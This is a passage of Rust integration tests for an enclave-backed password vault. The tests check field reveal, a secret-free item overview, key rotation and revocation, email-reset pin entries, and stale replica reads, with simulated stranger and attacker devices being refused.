    assert_eq!(call(&node, "reveal", body).await.unwrap()["value"], "hunter2-secret");
    // A bare 32-byte vault key is not bound to a vault: refused.
    let vault_key = keys::hkdf32(&dev.root, &format!("vault:{VAULT}"));
    let bare = cave_core::item::seal_to(&*vault_key, &dev.cloud_pub(), "cloud-keyset").unwrap();
    let (row, mut access) = dev.item("item-1", VAULT, "001", login_payload());
    access["encVaultKey"] = json!(serde_json::to_string(&bare).unwrap());
    let r = call(&node, "reveal", json!({"userId": USER, "itemRow": row, "accessRow": access, "field": "password", "origin": "https://example.com"})).await;
    assert_eq!(code(r), Code::Invalid);
}

/// Overview: secret-free shape with category, hasTotp and passkey rpIds; logged like a release.
#[tokio::test]
async fn k4_overview_is_secret_free_and_logged() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let mut payload = login_payload();
    payload["passkeys"] = json!([{"credentialId": "c", "rpId": "example.com", "keyValue": "{\"d\":\"secret\"}", "counter": 0}]);
    let (row, access) = dev.item("item-1", VAULT, "001", payload);
    let before = w.store.keys(LOG, "v1/").len();
    let out = call(&node, "overview", json!({"userId": USER, "rows": [{"itemRow": row, "accessRow": access}]})).await.unwrap();
    let it = &out["items"][0];
    assert_eq!(it["category"], "001");
    assert_eq!(it["hasTotp"], true);
    assert_eq!(it["passkeys"], json!([{"rpId": "example.com", "credentialId": "c"}]));
    let text = out.to_string();
    assert!(!text.contains("hunter2") && !text.contains("secret") && !text.contains("GEZDGNBV"));
    assert_eq!(w.store.keys(LOG, "v1/").len(), before + 1);
}

/// R1 + revoke: after a rotation (K1 → K2), a device still on K1 can revoke (protective), but K1 can no longer cancel a
/// reset or sign anything else.
#[tokio::test]
async fn r1_revoke_accepts_earlier_pinned_keys_but_nothing_else_does() {
    use ed25519_dalek::Signer as _;
    let w = World::new();
    let node = w.node().await;
    let k1 = Device::new(USER, 1);
    setup(&node, &k1).await;
    let k2 = Device::new(USER, 2);
    let ch = challenge(&node).await;
    let mut pin = json!({"v": 1, "kind": "pin", "userId": USER, "accountPub": k2.account_pub(), "logPub": k2.log_pub(),
        "at": ch["at"], "nonce": ch["nonce"]});
    let msg = cave_core::jcs::to_vec(&pin).unwrap();
    pin["prevSig"] = json!(b64::encode(k1.signing().sign(&msg).to_bytes()));
    pin["sig"] = json!(b64::encode(k2.signing().sign(&msg).to_bytes()));
    call(&node, "pin", json!({"userId": USER, "pin": pin})).await.unwrap();
    // K1 (rotated away) signs a revoke: accepted.
    let ch = challenge(&node).await;
    let r = call(&node, "revoke", json!({"userId": USER, "revoke": k1.revoke(ch["logHead"].as_u64().unwrap(), T0)})).await.unwrap();
    assert_eq!(r["receipt"]["type"], "revoke");
    // A stranger's key is still refused.
    let stranger = Device::new(USER, 7);
    let ch = challenge(&node).await;
    assert_eq!(code(call(&node, "revoke", json!({"userId": USER, "revoke": stranger.revoke(ch["logHead"].as_u64().unwrap(), T0)})).await), Code::Forbidden);
    // K1 cannot sign a lease or cancel a reset any more.
    let ch = challenge(&node).await;
    let lease = k1.lease(&ch, "lease-old", "c9", T0 + types::DAY_MS, default_policy(VAULT));
    assert_eq!(code(call(&node, "grant", json!({"userId": USER, "lease": lease})).await), Code::Forbidden);
    let attacker = Device::new(USER, 9);
    let ch = challenge(&node).await;
    let req = attacker.sign(json!({"v": 1, "kind": "reset", "action": "request", "userId": USER, "resetId": "r-2",
        "accountPub": attacker.account_pub(), "logPub": attacker.log_pub(), "at": ch["at"], "nonce": ch["nonce"], "emailProof": "x"}));
    call(&node, "reset", json!({"userId": USER, "reset": req})).await.unwrap();
    let ch = challenge(&node).await;
    let cancel_old = k1.sign(json!({"v": 1, "kind": "reset", "action": "cancel", "userId": USER, "resetId": "r-2", "at": ch["at"], "nonce": ch["nonce"]}));
    assert_eq!(code(call(&node, "reset", json!({"userId": USER, "reset": cancel_old})).await), Code::Forbidden);
    let cancel = k2.sign(json!({"v": 1, "kind": "reset", "action": "cancel", "userId": USER, "resetId": "r-2", "at": ch["at"], "nonce": ch["nonce"]}));
    call(&node, "reset", json!({"userId": USER, "reset": cancel})).await.unwrap();
}

/// Two replicas behind one NLB: a replica whose cached view predates another replica's writes must not refuse (or
/// report an old head) because of it.
#[tokio::test]
async fn g2_replica_with_a_stale_view_rereads_before_refusing() {
    let w = World::new();
    let a = w.node().await;
    let b = w.replica().await;
    let dev = Device::new(USER, 1);
    let ch = challenge(&b).await; // b caches an empty log
    assert_eq!(ch["logHead"], 0);
    let ch = challenge(&a).await;
    call(&a, "pin", json!({"userId": USER, "pin": dev.pin(&ch)})).await.unwrap();
    // b: challenge head must be current, and a grant must see the pin a wrote.
    let ch = challenge(&b).await;
    assert_eq!(ch["logHead"], 1);
    let lease = dev.lease(&ch, "lease-1", "c", T0 + types::DAY_MS, default_policy(VAULT));
    call(&b, "grant", json!({"userId": USER, "lease": lease})).await.unwrap();
    assert_eq!(reveal(&a, &dev, "password").await.unwrap()["value"], "hunter2-secret");
}

/// Pin entries carry the public header: {via:'pin', pin} for pins and rotations, and a completed email reset becomes
/// a {via:'reset', …} pin entry (body sealed to the new log key) before the next write.
#[tokio::test]
async fn r2_pin_entries_carry_the_public_pin_header() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let first: Value = serde_json::from_slice(&w.store.first(LOG, &types::log_key(USER, 1)).unwrap()).unwrap();
    assert_eq!(first["pin"]["via"], "pin");
    assert_eq!(first["pin"]["pin"]["accountPub"], dev.account_pub());
    let k2 = Device::new(USER, 2);
    let ch = challenge(&node).await;
    let req = k2.sign(json!({"v": 1, "kind": "reset", "action": "request", "userId": USER, "resetId": "r-1",
        "accountPub": k2.account_pub(), "logPub": k2.log_pub(), "at": ch["at"], "nonce": ch["nonce"], "emailProof": "x"}));
    call(&node, "reset", json!({"userId": USER, "reset": req})).await.unwrap();
    w.clock.advance(7 * types::DAY_MS + 1);
    let ch = challenge(&node).await;
    let lease = k2.lease(&ch, "lease-k2", "c2", w.clock.now.load(std::sync::atomic::Ordering::SeqCst) + types::DAY_MS, default_policy(VAULT));
    call(&node, "grant", json!({"userId": USER, "lease": lease})).await.unwrap();
    let keys = w.store.keys(LOG, &types::log_prefix(USER));
    let pin: Value = serde_json::from_slice(&w.store.first(LOG, &keys[keys.len() - 2]).unwrap()).unwrap();
    assert_eq!(pin["type"], "pin");
    assert_eq!(pin["pin"]["via"], "reset");
    assert_eq!(pin["pin"]["accountPub"], k2.account_pub());
    let grant: Value = serde_json::from_slice(&w.store.first(LOG, keys.last().unwrap()).unwrap()).unwrap();
    assert!(grant.get("pin").is_none());
    // The reset-pin body opens under the new log key.
    let sealed = b64::decode(pin["body"].as_str().unwrap()).unwrap();
    keys::hpke_open(&keys::log_secret(&k2.root).to_bytes(), keys::HPKE_INFO_LOG, &[], &sealed).unwrap();
}

/// A device that lost a rotation pin's receipt re-pins the same key (prevSig by that key) on a fresh challenge: the
/// enclave accepts it idempotently and returns a receipt.
#[tokio::test]
async fn r1_repin_of_the_current_key_is_idempotent() {
    use ed25519_dalek::Signer as _;
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let ch = challenge(&node).await;
    let mut pin = json!({"v": 1, "kind": "pin", "userId": USER, "accountPub": dev.account_pub(), "logPub": dev.log_pub(),
        "at": ch["at"], "nonce": ch["nonce"]});
    let msg = cave_core::jcs::to_vec(&pin).unwrap();
    pin["prevSig"] = json!(b64::encode(dev.signing().sign(&msg).to_bytes()));
    pin["sig"] = json!(b64::encode(dev.signing().sign(&msg).to_bytes()));
    let r = call(&node, "pin", json!({"userId": USER, "pin": pin})).await.unwrap();
    assert_eq!(r["receipt"]["type"], "pin");
    assert_eq!(r["entry"]["pin"]["via"], "pin");
    reveal(&node, &dev, "password").await.unwrap();
}
